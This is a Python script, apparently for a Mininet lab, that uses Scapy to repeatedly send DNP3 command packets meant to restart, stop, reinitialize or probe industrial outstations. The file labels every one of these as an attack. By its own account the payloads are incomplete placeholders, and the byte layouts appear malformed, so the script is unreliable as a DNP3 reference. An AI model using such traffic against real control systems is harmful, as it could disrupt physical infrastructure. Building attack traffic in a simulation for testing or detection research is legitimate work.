#!/usr/bin/env python3
"""
simulate_dnp3_attacks_loop.py

This script continuously sends one of several DNP3-based attack packets until manually
stopped (e.g., with Ctrl+C). The packets are minimal placeholder DNP3 payloads
for demonstration. A real ICS environment would require fully valid DNP3 frames.

USAGE EXAMPLES:

  1) Basic usage (send disable_unsolicited to 10.0.0.2 every 1 second):
     python3 simulate_dnp3_attacks_loop.py disable_unsolicited 10.0.0.2

  2) Specify Mininet interface (e.g., h1-eth0) and change interval to 0.5 seconds:
     python3 simulate_dnp3_attacks_loop.py info 10.0.0.2 --iface h1-eth0 --interval 0.5

  3) Warm Restart attack, using default interface, sending every 2 seconds:
     python3 simulate_dnp3_attacks_loop.py warm_restart 10.0.0.2 --interval 2

  4) Replay attack (placeholder example) to IP 10.0.0.5, sending once per second:
     python3 simulate_dnp3_attacks_loop.py replay 10.0.0.5

  ATTACK OPTIONS:
    disable_unsolicited : DNP3 Function Code 21 (Disable Unsolicited Messages)
    cold_restart        : DNP3 Function Code 13
    warm_restart        : DNP3 Function Code 14
    enumerate           : DNP3 "Read" scanning to discover possible objects/func codes
    info                : Another recon approach (repeated read requests)
    initialize_data     : DNP3 Function Code 15 (Initialize Data)
    mitm_dos            : Placeholder, real MITM requires ARP spoof or bridging
    replay              : Placeholder for re-sending captured frames
    stop_application    : DNP3 Function Code 18 (Stop Application)

Ctrl+C will stop the attack loop at any time.

Author: Vamsi
"""

import time
import argparse
from scapy.all import Ether, IP, TCP, Raw, sendp

# Common default port for DNP3
DNP3_PORT = 20000

def build_dnp3_packet(dst_ip, dnp3_payload, dst_mac=None):
    """
    Build a minimal Ether/IP/TCP packet with a raw DNP3 payload.

    :param dst_ip:       The IP address of the target host (string).
    :param dnp3_payload: Raw byte string representing the "DNP3" data.
    :param dst_mac:      Optional. If provided, sets the Ethernet dst MAC. 
                         Otherwise, scapy will use ARP to resolve automatically.
    :return:             A Scapy packet (Ether / IP / TCP / Raw).
    """
    # If no MAC is specified, default to Ether() with a broadcast src or ARP resolution.
    ether_layer = Ether(dst=dst_mac) if dst_mac else Ether()
    ip_layer = IP(dst=dst_ip)
    # Arbitrary source port 12345
    tcp_layer = TCP(dport=DNP3_PORT, sport=12345)

    packet = ether_layer / ip_layer / tcp_layer / Raw(load=dnp3_payload)
    return packet


def attack_disable_unsolicited(dst_ip, iface=None):
    """
    Disable Unsolicited Messages Attack (Function Code 21, 0x15).
    This typically stops an outstation from sending event data spontaneously.

    :param dst_ip:  Target IP to send the packet to (str).
    :param iface:   Optional interface name in Mininet or your environment.
    
    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py disable_unsolicited 10.0.0.2
      python3 simulate_dnp3_attacks_loop.py disable_unsolicited 10.0.0.2 --iface h1-eth0
    """
    dnp3_payload = b"\x05\x64\x05\xC0\x01\x00\x15\x00"  
    pkt = build_dnp3_packet(dst_ip, dnp3_payload)
    sendp(pkt, iface=iface, verbose=0)


def attack_cold_restart(dst_ip, iface=None):
    """
    Cold Restart Attack (Function Code 13, 0x0D).
    Forces a full restart of the targeted outstation if it honors this code.

    :param dst_ip:  Target IP (str).
    :param iface:   Optional interface (str).
    
    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py cold_restart 10.0.0.2
      python3 simulate_dnp3_attacks_loop.py cold_restart 10.0.0.2 --interval 2
    """
    dnp3_payload = b"\x05\x64\x05\xC0\x01\x00\x0D\x00"
    pkt = build_dnp3_packet(dst_ip, dnp3_payload)
    sendp(pkt, iface=iface, verbose=0)


def attack_warm_restart(dst_ip, iface=None):
    """
    Warm Restart Attack (Function Code 14, 0x0E).
    Triggers a partial restart of the outstation.

    :param dst_ip: Target IP (str).
    :param iface:  Optional interface (str).
    
    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py warm_restart 10.0.0.2
    """
    dnp3_payload = b"\x05\x64\x05\xC0\x01\x00\x0E\x00"
    pkt = build_dnp3_packet(dst_ip, dnp3_payload)
    sendp(pkt, iface=iface, verbose=0)


def attack_enumerate(dst_ip, iface=None):
    """
    Enumerate Attack. Typically a "Read" request spam to probe capabilities.

    :param dst_ip: Target IP.
    :param iface:  Interface for scapy.
    
    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py enumerate 10.0.0.2
      python3 simulate_dnp3_attacks_loop.py enumerate 10.0.0.2 --interval 0.2
    """
    dnp3_payload = b"\x05\x64\x05\xC0\x01\x00\x01\x00"  # Suppose function code=1 "Read"
    pkt = build_dnp3_packet(dst_ip, dnp3_payload)
    sendp(pkt, iface=iface, verbose=0)


def attack_info(dst_ip, iface=None):
    """
    Info Attack. Another recon approach, sending repeated 'Read' or 'Device Attr' requests.

    :param dst_ip: The IP of the victim host.
    :param iface:  Optional interface name.
    
    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py info 10.0.0.2
    """
    dnp3_payload = b"\x05\x64\x05\xC0\x01\x00\x01\x00"  # Another read-like request.
    pkt = build_dnp3_packet(dst_ip, dnp3_payload)
    sendp(pkt, iface=iface, verbose=0)


def attack_initialize_data(dst_ip, iface=None):
    """
    Initialize Data Attack (Function Code 15, 0x0F).
    Potentially resets outstation data to defaults.

    :param dst_ip: Target IP (str).
    :param iface:  Interface name (str).
    
    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py initialize_data 10.0.0.2
    """
    dnp3_payload = b"\x05\x64\x05\xC0\x01\x00\x0F\x00"
    pkt = build_dnp3_packet(dst_ip, dnp3_payload)
    sendp(pkt, iface=iface, verbose=0)


def attack_mitm_dos_notice():
    """
    MITM-DoS Attack is not a single packet, but an ongoing ARP spoof or bridging approach.
    We put a placeholder message here. If you truly want to run it in a loop, you'd do so
    with ARP spoof logic in Python or external tools like 'ettercap'.

    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py mitm_dos 10.0.0.2
    """
    print("[!] MITM-DoS requires ARP spoofing or bridging, not just one packet. Placeholder only.")


def attack_replay(dst_ip, iface=None):
    """
    Replay Attack (Placeholder).
    Typically replays previously captured legitimate DNP3 frames. 
    Here we send a minimal example for demonstration.

    :param dst_ip: Victim's IP address.
    :param iface:  (Optional) The interface to use.
    
    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py replay 10.0.0.2
    """
    dnp3_payload = b"\x05\x64\x05\xC0\x01\x00\x03\x00"  # Example function code=3
    pkt = build_dnp3_packet(dst_ip, dnp3_payload)
    sendp(pkt, iface=iface, verbose=0)


def attack_stop_application(dst_ip, iface=None):
    """
    Stop Application Attack (Function Code 18, 0x12).
    Halts the outstation's application layer, if accepted.

    :param dst_ip: IP address of the target.
    :param iface:  Interface name for scapy.
    
    EXAMPLE CALL:
      python3 simulate_dnp3_attacks_loop.py stop_application 10.0.0.2
    """
    dnp3_payload = b"\x05\x64\x05\xC0\x01\x00\x12\x00"
    pkt = build_dnp3_packet(dst_ip, dnp3_payload)
    sendp(pkt, iface=iface, verbose=0)


def main():
    parser = argparse.ArgumentParser(
        description="Continuously send a chosen DNP3 attack traffic until Ctrl+C."
    )
    parser.add_argument(
        "attack",
        choices=[
            "disable_unsolicited", "cold_restart", "warm_restart", "enumerate",
            "info", "initialize_data", "mitm_dos", "replay", "stop_application"
        ],
        help="Type of DNP3 attack to send continuously."
    )
    parser.add_argument(
        "target_ip",
        help="Target IP address (e.g. 10.0.0.2)."
    )
    parser.add_argument(
        "--iface",
        default=None,
        help="Optional outgoing interface (e.g., h1-eth0)."
    )
    parser.add_argument(
        "--interval",
        type=float,
        default=1.0,
        help="Delay (in seconds) between each attack send. Default is 1 second."
    )
    args = parser.parse_args()

    print(f"[+] Starting '{args.attack}' attack loop against {args.target_ip}.")
    print("[+] Press Ctrl+C to stop.")
    if args.iface:
        print(f"[+] Sending on interface: {args.iface}")
    print(f"[+] Interval between sends: {args.interval} second(s)")

    # Keep sending the chosen attack packet until user stops with Ctrl+C
    try:
        while True:
            if args.attack == "disable_unsolicited":
                attack_disable_unsolicited(args.target_ip, args.iface)
            elif args.attack == "cold_restart":
                attack_cold_restart(args.target_ip, args.iface)
            elif args.attack == "warm_restart":
                attack_warm_restart(args.target_ip, args.iface)
            elif args.attack == "enumerate":
                attack_enumerate(args.target_ip, args.iface)
            elif args.attack == "info":
                attack_info(args.target_ip, args.iface)
            elif args.attack == "initialize_data":
                attack_initialize_data(args.target_ip, args.iface)
            elif args.attack == "mitm_dos":
                attack_mitm_dos_notice()
            elif args.attack == "replay":
                attack_replay(args.target_ip, args.iface)
            elif args.attack == "stop_application":
                attack_stop_application(args.target_ip, args.iface)
            else:
                print("Unknown attack. Exiting loop.")
                break

            # Sleep for the desired interval between sends
            time.sleep(args.interval)

    except KeyboardInterrupt:
        print("\n[!] Attack loop interrupted (Ctrl+C). Exiting now.")

if __name__ == "__main__":
    main()
